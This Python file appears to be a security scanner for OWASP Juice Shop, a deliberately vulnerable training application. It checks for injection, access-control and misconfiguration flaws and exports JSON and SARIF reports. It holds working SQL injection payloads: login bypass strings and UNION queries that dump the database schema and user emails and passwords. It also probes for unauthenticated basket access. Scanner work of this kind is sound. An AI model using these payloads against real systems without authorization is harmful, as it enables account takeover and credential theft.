"""
vuln_scanner.py — DAST scanner for OWASP Juice Shop.

Automated vulnerability scanner targeting OWASP Juice Shop, a modern
SPA/REST-API-based intentionally vulnerable web application. Detects
SQL injection, insecure direct object references, information
disclosure, and security misconfiguration issues aligned with the
OWASP Top 10 (2021).

Findings are mapped to OWASP and CWE identifiers and can be exported
as either JSON or SARIF 2.1.0 for native integration with GitHub Code
Scanning, SIEMs, and CI/CD pipelines.

Author: Sebastián Rivera Valencia

Usage:
    python vuln_scanner.py
    python vuln_scanner.py --target http://127.0.0.1:3000
    python vuln_scanner.py --output report.json
    python vuln_scanner.py --sarif report.sarif
    python vuln_scanner.py --sarif report.sarif --fail-on-critical
"""

import argparse
import json
import sys
from datetime import datetime, timezone

import requests
from colorama import Fore, Style, init
from tabulate import tabulate

init(autoreset=True)

SCANNER_NAME = "juice-shop-scanner"
SCANNER_VERSION = "1.0.0"
SCANNER_INFO_URI = "https://github.com/SebastianRV22/web-security-toolkit"


class JuiceShopScanner:
    """DAST scanner targeting OWASP Juice Shop."""

    def __init__(self, target_url):
        self.target = target_url.rstrip("/")
        self.session = requests.Session()
        # Some Juice Shop deployments block bot-like User-Agents; use a
        # realistic browser UA to avoid false negatives.
        self.session.headers.update({
            "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) SecurityScanner/1.0"
        })
        self.findings = []
        self.start_time = datetime.now(timezone.utc)

    # ------------------------------------------------------------------
    # Utility helpers
    # ------------------------------------------------------------------
    def _add_finding(self, vuln, endpoint, severity, owasp, cwe, payload, evidence):
        self.findings.append({
            "vulnerability": vuln,
            "endpoint": endpoint,
            "severity": severity,
            "owasp": owasp,
            "cwe": cwe,
            "payload": payload,
            "evidence": evidence,
        })

    def banner(self):
        print(Fore.CYAN + "=" * 60)
        print(Fore.CYAN + f"   OWASP Juice Shop Vulnerability Scanner v{SCANNER_VERSION}")
        print(Fore.CYAN + "   Target: " + self.target)
        print(Fore.CYAN + "   Started: " + self.start_time.strftime("%Y-%m-%d %H:%M:%S UTC"))
        print(Fore.CYAN + "=" * 60 + Style.RESET_ALL)
        print()

    def check_target_alive(self):
        try:
            r = self.session.get(self.target, timeout=10)
            if r.status_code == 200:
                print(Fore.GREEN + "[+] Target is alive (HTTP 200)" + Style.RESET_ALL)
                return True
            print(Fore.YELLOW + f"[!] Target returned HTTP {r.status_code}" + Style.RESET_ALL)
            return False
        except requests.exceptions.RequestException as e:
            print(Fore.RED + f"[-] Target unreachable: {e}" + Style.RESET_ALL)
            return False

    # ------------------------------------------------------------------
    # 1. SQL Injection on the login endpoint
    # ------------------------------------------------------------------
    def test_sqli_login(self):
        print(Fore.CYAN + "\n[*] Testing: SQL Injection on /rest/user/login" + Style.RESET_ALL)

        payloads = [
            {
                "name": "Auth bypass (' OR 1=1--)",
                "email": "' OR 1=1--",
                "password": "anything",
            },
            {
                "name": "Admin login bypass (admin@juice-sh.op'--)",
                "email": "admin@juice-sh.op'--",
                "password": "anything",
            },
        ]

        endpoint = f"{self.target}/rest/user/login"

        for p in payloads:
            try:
                r = self.session.post(endpoint,
                                      json={"email": p["email"], "password": p["password"]},
                                      timeout=10)
            except requests.exceptions.RequestException as e:
                print(Fore.RED + f"  [-] Request failed: {e}" + Style.RESET_ALL)
                continue

            try:
                data = r.json()
            except ValueError:
                data = {}

            # A successful login returns HTTP 200 with an authentication token.
            token = data.get("authentication", {}).get("token") if isinstance(data, dict) else None

            if r.status_code == 200 and token:
                print(Fore.RED + f"  [VULNERABLE] {p['name']}" + Style.RESET_ALL)
                print(Fore.YELLOW + f"    Payload email: {p['email']}" + Style.RESET_ALL)
                print(Fore.YELLOW + f"    Authentication token issued: {token[:40]}..." + Style.RESET_ALL)
                self._add_finding(
                    vuln="SQL Injection (Authentication Bypass)",
                    endpoint="/rest/user/login",
                    severity="Critical",
                    owasp="A03:2021 - Injection",
                    cwe="CWE-89",
                    payload=p["email"],
                    evidence="Authentication succeeded and JWT was issued without valid credentials",
                )
            else:
                print(Fore.GREEN + f"  [OK] {p['name']} - payload blocked" + Style.RESET_ALL)

    # ------------------------------------------------------------------
    # 2. SQL Injection on the product search endpoint
    # ------------------------------------------------------------------
    def test_sqli_search(self):
        print(Fore.CYAN + "\n[*] Testing: SQL Injection on /rest/products/search" + Style.RESET_ALL)

        payloads = [
            {
                "name": "Boolean SQLi (query error surfaces)",
                "q": "'))",
                "detect": "SQLITE_ERROR",
            },
            {
                "name": "UNION-based schema enumeration",
                "q": "')) UNION SELECT sql, 2, 3, 4, 5, 6, 7, 8, 9 FROM sqlite_master--",
                "detect": "CREATE TABLE",
            },
            {
                "name": "UNION-based user data extraction",
                "q": "')) UNION SELECT id, email, password, role, null, null, null, null, null FROM Users--",
                "detect": "@juice-sh.op",
            },
        ]

        endpoint = f"{self.target}/rest/products/search"

        for p in payloads:
            try:
                r = self.session.get(endpoint, params={"q": p["q"]}, timeout=10)
            except requests.exceptions.RequestException as e:
                print(Fore.RED + f"  [-] Request failed: {e}" + Style.RESET_ALL)
                continue

            body = r.text or ""

            # Detection is based on error signals or leaked schema/data appearing
            # in the response body.
            if p["detect"] in body:
                print(Fore.RED + f"  [VULNERABLE] {p['name']}" + Style.RESET_ALL)
                print(Fore.YELLOW + f"    Payload: {p['q']}" + Style.RESET_ALL)
                print(Fore.YELLOW + f"    Detected marker: '{p['detect']}'" + Style.RESET_ALL)
                self._add_finding(
                    vuln=f"SQL Injection ({p['name']})",
                    endpoint="/rest/products/search?q=",
                    severity="Critical",
                    owasp="A03:2021 - Injection",
                    cwe="CWE-89",
                    payload=p["q"],
                    evidence=f"Response contains marker '{p['detect']}' confirming injection",
                )
            else:
                print(Fore.GREEN + f"  [OK] {p['name']} - payload blocked" + Style.RESET_ALL)

    # ------------------------------------------------------------------
    # 3. Access to the admin score-board (Security Misconfiguration)
    # ------------------------------------------------------------------
    def test_admin_scoreboard_exposed(self):
        print(Fore.CYAN + "\n[*] Testing: Hidden admin panel exposure" + Style.RESET_ALL)

        # Juice Shop hides the score-board behind an unlinked route.
        # It is served as part of the SPA bundle; the presence of the route
        # in main.js is enough to confirm exposure.
        endpoint = f"{self.target}/main.js"
        try:
            r = self.session.get(endpoint, timeout=10)
        except requests.exceptions.RequestException as e:
            print(Fore.RED + f"  [-] Request failed: {e}" + Style.RESET_ALL)
            return

        body = r.text or ""

        if r.status_code == 200 and "score-board" in body:
            print(Fore.RED + "  [VULNERABLE] Score-board route discoverable in main.js" + Style.RESET_ALL)
            print(Fore.YELLOW + f"    Accessible at: {self.target}/#/score-board" + Style.RESET_ALL)
            self._add_finding(
                vuln="Hidden administrative route disclosed in client bundle",
                endpoint="/main.js",
                severity="High",
                owasp="A05:2021 - Security Misconfiguration",
                cwe="CWE-540",
                payload="N/A (static asset inspection)",
                evidence="Client-side JavaScript bundle contains reference to /#/score-board",
            )
        else:
            print(Fore.GREEN + "  [OK] Score-board route not disclosed" + Style.RESET_ALL)

    # ------------------------------------------------------------------
    # 4. Sensitive files exposed via /ftp/
    # ------------------------------------------------------------------
    def test_sensitive_files_exposure(self):
        print(Fore.CYAN + "\n[*] Testing: Sensitive file exposure via /ftp/" + Style.RESET_ALL)

        # Well-known Juice Shop files accessible without authentication.
        candidates = [
            "/ftp/",
            "/ftp/package.json.bak",
            "/ftp/coupons_2013.md.bak",
        ]

        found = []
        for path in candidates:
            try:
                r = self.session.get(f"{self.target}{path}", timeout=10)
            except requests.exceptions.RequestException:
                continue

            if r.status_code == 200 and len(r.text) > 0:
                found.append(path)

        if found:
            print(Fore.RED + f"  [VULNERABLE] {len(found)} sensitive file(s) reachable" + Style.RESET_ALL)
            for p in found:
                print(Fore.YELLOW + f"    Exposed: {p}" + Style.RESET_ALL)
            self._add_finding(
                vuln="Sensitive file exposure through public /ftp/ directory",
                endpoint="/ftp/",
                severity="High",
                owasp="A05:2021 - Security Misconfiguration",
                cwe="CWE-538",
                payload="N/A (directory browsing)",
                evidence=f"Publicly accessible files: {', '.join(found)}",
            )
        else:
            print(Fore.GREEN + "  [OK] No sensitive files reachable via /ftp/" + Style.RESET_ALL)

    # ------------------------------------------------------------------
    # 5. Missing security headers
    # ------------------------------------------------------------------
    def test_security_headers(self):
        print(Fore.CYAN + "\n[*] Testing: Security response headers" + Style.RESET_ALL)

        try:
            r = self.session.get(self.target, timeout=10)
        except requests.exceptions.RequestException as e:
            print(Fore.RED + f"  [-] Request failed: {e}" + Style.RESET_ALL)
            return

        required_headers = {
            "Content-Security-Policy": "Mitigates XSS by restricting script sources",
            "Strict-Transport-Security": "Forces HTTPS-only communication",
            "X-Content-Type-Options": "Prevents MIME sniffing attacks",
            "X-Frame-Options": "Mitigates clickjacking",
            "Referrer-Policy": "Controls Referer header leakage",
        }

        missing = [h for h in required_headers if h not in r.headers]

        if missing:
            print(Fore.RED + f"  [VULNERABLE] {len(missing)} security header(s) missing" + Style.RESET_ALL)
            for h in missing:
                print(Fore.YELLOW + f"    Missing: {h}" + Style.RESET_ALL)
            self._add_finding(
                vuln="Missing HTTP security response headers",
                endpoint="/",
                severity="Medium",
                owasp="A05:2021 - Security Misconfiguration",
                cwe="CWE-693",
                payload="N/A (header inspection)",
                evidence=f"Missing headers: {', '.join(missing)}",
            )
        else:
            print(Fore.GREEN + "  [OK] All recommended security headers present" + Style.RESET_ALL)

    # ------------------------------------------------------------------
    # 6. Insecure Direct Object Reference (IDOR) on basket lookup
    # ------------------------------------------------------------------
    def test_idor_basket(self):
        print(Fore.CYAN + "\n[*] Testing: Insecure Direct Object Reference on /rest/basket/" + Style.RESET_ALL)

        # Attempt to fetch basket 1 without authentication.
        # A properly protected endpoint should return 401 or 403.
        endpoint = f"{self.target}/rest/basket/1"
        try:
            r = self.session.get(endpoint, timeout=10)
        except requests.exceptions.RequestException as e:
            print(Fore.RED + f"  [-] Request failed: {e}" + Style.RESET_ALL)
            return

        # Any response other than 401/403 without providing a token indicates
        # weak authorization boundaries.
        if r.status_code not in (401, 403):
            print(Fore.RED + f"  [VULNERABLE] Basket endpoint returned HTTP {r.status_code} without auth" + Style.RESET_ALL)
            self._add_finding(
                vuln="Broken Object Level Authorization on /rest/basket/{id}",
                endpoint="/rest/basket/1",
                severity="High",
                owasp="A01:2021 - Broken Access Control",
                cwe="CWE-639",
                payload="Unauthenticated GET",
                evidence=f"Endpoint returned HTTP {r.status_code} without valid authentication",
            )
        else:
            print(Fore.GREEN + f"  [OK] Basket endpoint properly protected (HTTP {r.status_code})" + Style.RESET_ALL)

    # ------------------------------------------------------------------
    # Summary + exports
    # ------------------------------------------------------------------
    def print_summary(self):
        print(Fore.CYAN + "\n" + "=" * 60)
        print(Fore.CYAN + "   SCAN SUMMARY")
        print(Fore.CYAN + "=" * 60 + Style.RESET_ALL)

        if not self.findings:
            print(Fore.GREEN + "  No vulnerabilities found." + Style.RESET_ALL)
            return

        rows = []
        for i, f in enumerate(self.findings, start=1):
            sev = f["severity"]
            colour = Fore.RED if sev == "Critical" else (Fore.MAGENTA if sev == "High" else Fore.YELLOW)
            rows.append([
                i,
                f["vulnerability"][:42],
                f["endpoint"][:25],
                colour + sev + Style.RESET_ALL,
                f["owasp"][:28],
                f["cwe"],
            ])

        print(tabulate(rows,
                       headers=["#", "Vulnerability", "Endpoint", "Severity", "OWASP", "CWE"],
                       tablefmt="grid"))

        critical = sum(1 for f in self.findings if f["severity"] == "Critical")
        high = sum(1 for f in self.findings if f["severity"] == "High")
        medium = sum(1 for f in self.findings if f["severity"] == "Medium")
        print()
        print(Fore.RED + f"  Critical: {critical}" + Style.RESET_ALL)
        print(Fore.MAGENTA + f"  High:     {high}" + Style.RESET_ALL)
        print(Fore.YELLOW + f"  Medium:   {medium}" + Style.RESET_ALL)
        print(Fore.CYAN + f"  Total:    {len(self.findings)}" + Style.RESET_ALL)

    def export_json(self, filepath):
        report = {
            "scanner": f"OWASP Juice Shop Vulnerability Scanner v{SCANNER_VERSION}",
            "target": self.target,
            "scan_started": self.start_time.isoformat(),
            "scan_finished": datetime.now(timezone.utc).isoformat(),
            "total_findings": len(self.findings),
            "findings": self.findings,
        }
        try:
            with open(filepath, "w", encoding="utf-8") as fh:
                json.dump(report, fh, indent=2, ensure_ascii=False)
            print(Fore.GREEN + f"\n[+] JSON report saved to: {filepath}" + Style.RESET_ALL)
        except OSError as e:
            print(Fore.RED + f"\n[-] Could not write JSON report: {e}" + Style.RESET_ALL)

    # ------------------------------------------------------------------
    # SARIF 2.1.0 export
    # ------------------------------------------------------------------
    def _severity_to_sarif_level(self, sev):
        return {"Critical": "error", "High": "error", "Medium": "warning", "Low": "note"}.get(sev, "warning")

    def _severity_to_sarif_rank(self, sev):
        return {"Critical": 95.0, "High": 80.0, "Medium": 50.0, "Low": 20.0}.get(sev, 50.0)

    def _build_sarif_rules(self):
        seen = {}
        for f in self.findings:
            if f["cwe"] in seen:
                continue
            cwe_number = f["cwe"].replace("CWE-", "")
            seen[f["cwe"]] = {
                "id": f["cwe"],
                "name": f["vulnerability"].replace(" ", "").replace("(", "").replace(")", "")[:64],
                "shortDescription": {"text": f["vulnerability"]},
                "fullDescription": {"text": f"{f['vulnerability']} - Mapped to {f['owasp']}"},
                "helpUri": f"https://cwe.mitre.org/data/definitions/{cwe_number}.html",
                "properties": {
                    "tags": ["security", f["owasp"].split(" - ")[0]],
                    "precision": "high",
                    "security-severity": str(self._severity_to_sarif_rank(f["severity"])),
                },
            }
        return list(seen.values())

    def export_sarif(self, filepath):
        rules = self._build_sarif_rules()

        results = []
        for f in self.findings:
            results.append({
                "ruleId": f["cwe"],
                "level": self._severity_to_sarif_level(f["severity"]),
                "rank": self._severity_to_sarif_rank(f["severity"]),
                "message": {
                    "text": f"{f['vulnerability']} on {f['endpoint']}. {f['evidence']}."
                },
                "locations": [{
                    "physicalLocation": {
                        "artifactLocation": {
                            "uri": f["endpoint"].lstrip("/") or "index",
                            "uriBaseId": "%SRCROOT%",
                        }
                    }
                }],
                "properties": {
                    "owasp": f["owasp"],
                    "severity": f["severity"],
                    "payload": f["payload"],
                },
            })

        sarif = {
            "$schema": "https://json.schemastore.org/sarif-2.1.0.json",
            "version": "2.1.0",
            "runs": [{
                "tool": {
                    "driver": {
                        "name": SCANNER_NAME,
                        "version": SCANNER_VERSION,
                        "informationUri": SCANNER_INFO_URI,
                        "rules": rules,
                    }
                },
                "invocations": [{
                    "executionSuccessful": True,
                    "startTimeUtc": self.start_time.strftime("%Y-%m-%dT%H:%M:%SZ"),
                    "endTimeUtc": datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ"),
                }],
                "results": results,
            }],
        }

        try:
            with open(filepath, "w", encoding="utf-8") as fh:
                json.dump(sarif, fh, indent=2, ensure_ascii=False)
            print(Fore.GREEN + f"\n[+] SARIF report saved to: {filepath}" + Style.RESET_ALL)
            print(Fore.CYAN + "    Upload to GitHub Code Scanning via GitHub Actions:" + Style.RESET_ALL)
            print(Fore.CYAN + "      uses: github/codeql-action/upload-sarif@v3" + Style.RESET_ALL)
        except OSError as e:
            print(Fore.RED + f"\n[-] Could not write SARIF report: {e}" + Style.RESET_ALL)


def parse_args():
    parser = argparse.ArgumentParser(
        description="Automated DAST vulnerability scanner for OWASP Juice Shop.",
        epilog="Reports can be exported as JSON (--output) or SARIF 2.1.0 (--sarif) for GitHub Code Scanning."
    )
    parser.add_argument("--target", default="http://127.0.0.1:3000",
                        help="Target URL (default: http://127.0.0.1:3000)")
    parser.add_argument("--output", default=None,
                        help="Save findings to this JSON file (custom format)")
    parser.add_argument("--sarif", default=None,
                        help="Save findings in SARIF 2.1.0 format (for GitHub Code Scanning)")
    parser.add_argument("--fail-on-critical", action="store_true",
                        help="Exit with code 2 if any Critical finding is detected (useful for CI/CD)")
    return parser.parse_args()


def main():
    args = parse_args()
    scanner = JuiceShopScanner(args.target)
    scanner.banner()

    if not scanner.check_target_alive():
        print(Fore.RED + "[-] Aborting scan. Make sure the target is reachable." + Style.RESET_ALL)
        sys.exit(1)

    scanner.test_sqli_login()
    scanner.test_sqli_search()
    scanner.test_admin_scoreboard_exposed()
    scanner.test_sensitive_files_exposure()
    scanner.test_security_headers()
    scanner.test_idor_basket()
    scanner.print_summary()

    if args.output:
        scanner.export_json(args.output)
    if args.sarif:
        scanner.export_sarif(args.sarif)

    if args.fail_on_critical:
        critical = sum(1 for f in scanner.findings if f["severity"] == "Critical")
        if critical > 0:
            print(Fore.RED + f"\n[!] {critical} Critical finding(s) detected. Exiting with code 2." + Style.RESET_ALL)
            sys.exit(2)


if __name__ == "__main__":
    main()
